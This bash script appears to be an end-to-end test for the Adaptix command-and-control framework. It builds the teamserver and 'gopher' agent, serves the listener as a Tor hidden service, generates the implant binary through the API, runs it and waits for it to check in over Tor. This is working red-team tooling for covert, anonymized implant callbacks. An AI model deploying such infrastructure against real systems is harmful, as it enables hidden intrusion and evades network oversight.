#!/bin/bash
# E2E: gopher -> SOCKS5 (tor client) -> <onion>:4444 -> tor hidden service -> 127.0.0.1:4444 -> teamserver
# Runs INSIDE the adaptix-builder image with the worktree mounted at /w (named volumes keep
# the Go module/build cache between runs):
#   docker run --rm -v "<worktree>:/w" -v adaptix-gomod:/go/pkg/mod -v adaptix-gocache:/root/.cache/go-build \
#     adaptix-builder:1.25.4 bash /w/build/stealth/e2e-gopher-tor.sh
# Expected last line: E2E_OK online=1 external_ip=127.0.0.1
set -euo pipefail
export PATH=/usr/local/go/bin:$PATH GOEXPERIMENT=jsonv2,greenteagc
S=/w/AdaptixC2/AdaptixServer
TS=/tmp/ts
LOG=$TS/ts.log
cleanup() { pkill -f /tmp/agent.bin 2>/dev/null || true; pkill -f "DataDirectory /tmp/torclient" 2>/dev/null || true; pkill -f "$TS/adaptixserver" 2>/dev/null || true; pkill -f "tor-" 2>/dev/null || true; }
trap cleanup EXIT

echo "[1/6] plugins"
cd "$S"
make -C extenders/gopher_listener_tcp >/dev/null
cp extenders/gopher_listener_tcp/dist/*.so extenders/gopher_listener_tcp/
(cd extenders/gopher_agent && go build -buildmode=plugin -ldflags="-s -w" -o agent_gopher.so pl_main.go pl_utils.go)
(cd extenders/gopher_agent/src_gopher && go mod download)
ls -la extenders/gopher_listener_tcp/*.so extenders/gopher_agent/*.so | awk '{print "    " $5, $9}'

echo "[2/6] teamserver (gopher-only profile, self-signed cert)"
rm -rf "$TS"; mkdir -p "$TS"
go build -buildvcs=false -ldflags="-s -w" -o "$TS/adaptixserver" .
python3 - <<'PY'
import re
s = open('/w/AdaptixC2/AdaptixServer/profile.yaml').read()
s = re.sub(r'\n    - "extenders/[^"]+"', '', s)
s = s.replace('  extenders:\n', '  extenders:\n    - "extenders/gopher_listener_tcp/config.yaml"\n    - "extenders/gopher_agent/config.yaml"\n')
open('/tmp/ts/profile.yaml', 'w').write(s)
PY
cp "$S/404page.html" "$TS/"
openssl req -x509 -nodes -newkey rsa:2048 -subj "/CN=adaptix-e2e" -keyout "$TS/server.rsa.key" -out "$TS/server.rsa.crt" -days 3650 >/dev/null 2>&1
ls "$TS/server.rsa.crt" >/dev/null || { echo "CERT_GEN_FAILED"; exit 1; }
ln -sfn "$S/extenders" "$TS/extenders"
cd "$TS" && (nohup ./adaptixserver -profile profile.yaml > "$LOG" 2>&1 &)
for i in $(seq 1 20); do sleep 1; grep -q "failed to open plugin" "$LOG" 2>/dev/null && { echo "PLUGIN_ERROR"; grep -i "plugin\|registered" "$LOG" | head; exit 1; }; curl -sk -o /dev/null https://127.0.0.1:4321/ && break; done
echo "    teamserver up; plugin errors: $(grep -ci 'failed to open plugin' "$LOG" || true)"

api() { # api <method> <path> <json-body>
  curl -sk -X "$1" "https://127.0.0.1:4321/endpoint$2" -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' ${3:+-d "$3"}
}
TOKEN=$(curl -sk -X POST https://127.0.0.1:4321/endpoint/login -H 'Content-Type: application/json' -d '{"password":"pass"}' | python3 -c 'import sys,json;print(json.load(sys.stdin)["access_token"])')

echo "[3/6] create GopherTCP listener with tor_mode=managed (waits for onion)"
api POST /listener/create '{"name":"tor1","type":"GopherTCP","config":"{\"host_bind\":\"0.0.0.0\",\"port_bind\":4444,\"callback_addresses\":\"placeholder:4444\",\"encrypt_key\":\"00112233445566778899aabbccddeeff\",\"tcp_banner\":\"\",\"timeout\":60,\"tor_mode\":\"managed\"}"}'; echo
ONION=""
for i in $(seq 1 30); do
  sleep 3
  ONION=$(api GET /listener/list | python3 -c 'import sys,json;r=[x for x in json.load(sys.stdin) if x.get("l_name")=="tor1"];print(r[0]["l_agent_addr"].split(":")[0] if r and ".onion" in r[0].get("l_agent_addr","") else "")' 2>/dev/null || true)
  [ -n "$ONION" ] && break
done
[ -n "$ONION" ] || { echo "NO_ONION"; tail -5 "$TS"/data/listener/tor-tor1/tor.log 2>/dev/null; tail -20 "$LOG"; exit 1; }
echo "    onion=$ONION"

echo "[4/6] tor client (SOCKS5 19050) for the gopher"
mkdir -p /tmp/torclient
(nohup tor --SocksPort 127.0.0.1:19050 --DataDirectory /tmp/torclient --Log "notice file /tmp/torclient/log" >/dev/null 2>&1 &)
for i in $(seq 1 24); do sleep 5; grep -q "Bootstrapped 100%" /tmp/torclient/log 2>/dev/null && break; done
grep -q "Bootstrapped 100%" /tmp/torclient/log || { echo "CLIENT_TOR_TIMEOUT"; tail -5 /tmp/torclient/log; exit 1; }
echo "    client tor bootstrapped"

echo "[5/6] generate gopher (linux/amd64, tor_socks_port=19050) and run it"
api POST /agent/generate '{"agent":"gopher","listener_name":["tor1"],"config":"{\"os\":\"linux\",\"arch\":\"amd64\",\"reconn_timeout\":\"5s\",\"reconn_count\":100,\"tor_socks_port\":19050}"}' \
  | python3 -c 'import sys,json,base64;r=json.load(sys.stdin);assert r.get("ok"),r;f,c=r["message"].split(":",1);open("/tmp/agent.bin","wb").write(base64.b64decode(c));print("    payload",f,len(base64.b64decode(c)),"bytes")'
chmod +x /tmp/agent.bin
(nohup /tmp/agent.bin >/tmp/agent.out 2>&1 &)

echo "[6/6] wait for the gopher to check in through Tor"
ONLINE=0
for i in $(seq 1 20); do
  sleep 3
  ONLINE=$(api GET /agent/list | python3 -c 'import sys,json;a=[x for x in json.load(sys.stdin) if x.get("a_mark")=="" and x.get("a_name")=="gopher"];print(len(a))' 2>/dev/null || echo 0)
  [ "$ONLINE" != "0" ] && break
done
EXT=$(api GET /agent/list | python3 -c 'import sys,json;a=[x for x in json.load(sys.stdin) if x.get("a_mark")=="" and x.get("a_name")=="gopher"];print(a[0]["a_external_ip"] if a else "-")')
if [ "$ONLINE" != "0" ]; then echo "E2E_OK online=$ONLINE external_ip=$EXT"; else echo "E2E_FAIL"; tail -20 "$LOG"; cat /tmp/agent.out 2>/dev/null | tail -5; exit 1; fi
